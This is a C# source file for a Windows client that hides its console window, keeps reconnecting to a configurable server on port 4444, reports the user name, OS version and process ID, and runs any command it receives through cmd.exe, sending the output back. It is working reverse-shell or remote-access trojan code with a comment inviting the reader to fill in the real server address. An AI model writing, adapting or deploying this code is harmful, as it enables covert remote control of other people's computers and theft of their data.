using System;
using System.Text;
using System.IO;
using System.Net.Sockets;
using System.Diagnostics;
using System.Runtime.InteropServices;
using System.Threading;

namespace Client
{
    class Program
    {
        // P/Invoke to hide console window
        [DllImport("kernel32.dll")]
        static extern IntPtr GetConsoleWindow();

        [DllImport("user32.dll")]
        static extern bool ShowWindow(IntPtr hWnd, int nCmdShow);

        const int SW_HIDE = 0;

        static void Main(string[] args)
        {
            // Hide the console window
            var handle = GetConsoleWindow();
            ShowWindow(handle, SW_HIDE);

            string host = "127.0.0.1"; // Replaced __SERVER_IP__ with 127.0.0.1
            int port = 4444; // Replace 12345 with your actual server port
            
            while (true) // Keep trying to connect
            {
                try
                {
                    using (TcpClient client = new TcpClient(host, port))
                    {
                        using (Stream stream = client.GetStream())
                        {
                            using (StreamReader rdr = new StreamReader(stream, Encoding.UTF8))
                            {
                                using (StreamWriter wtr = new StreamWriter(stream, Encoding.UTF8) { AutoFlush = true })
                                {
                                    // Send client info first
                                    string osVersion = Environment.OSVersion.VersionString;
                                    string userName = Environment.UserName;
                                    string arch = Environment.Is64BitOperatingSystem ? "x64" : "x86";
                                    int processId = Environment.ProcessId; // Get current process ID
                                    wtr.WriteLine($"INFO|{userName}|{osVersion}|{arch}|{processId}"); // Include ProcessId

                                    while (true)
                                    {
                                        string? receivedMessage = rdr.ReadLine();
                                        if (string.IsNullOrEmpty(receivedMessage))
                                        {
                                            break; // Server disconnected
                                        }

                                        if (receivedMessage.StartsWith("CMD|"))
                                        {
                                            string command = receivedMessage.Substring(4); // Remove "CMD|" prefix
                                            string output = ExecuteCommand(command);
                                            wtr.WriteLine(output);
                                        }
                                        else if (receivedMessage.StartsWith("MSG|"))
                                        {
                                            // This is a message, not a command to execute.
                                            // Do nothing or log it if needed for debugging.
                                        }
                                        else
                                        {
                                            // Unrecognized message type, treat as command for backward compatibility or error
                                            string output = ExecuteCommand(receivedMessage);
                                            wtr.WriteLine(output);
                                        }
                                    }
                                }
                            }
                        }
                    }
                }
                catch
                {
                    // Connection failed or lost, wait 5 seconds before retrying
                    Thread.Sleep(5000);
                }
            }
        }

        private static string ExecuteCommand(string command)
        {
            try
            {
                ProcessStartInfo procStartInfo = new ProcessStartInfo("cmd", "/c " + command)
                {
                    RedirectStandardOutput = true,
                    RedirectStandardError = true,
                    UseShellExecute = false,
                    CreateNoWindow = true
                };

                using (Process process = new Process { StartInfo = procStartInfo })
                {
                    process.Start();

                    // Read output and error streams
                    string result = process.StandardOutput.ReadToEnd();
                    string error = process.StandardError.ReadToEnd();
                    
                    process.WaitForExit();

                    if (!string.IsNullOrEmpty(error))
                    {
                        return $"ERROR: {error}";
                    }
                    return result;
                }
            }
            catch (Exception e)
            {
                return $"Exception during command execution: {e.Message}";
            }
        }
    }
}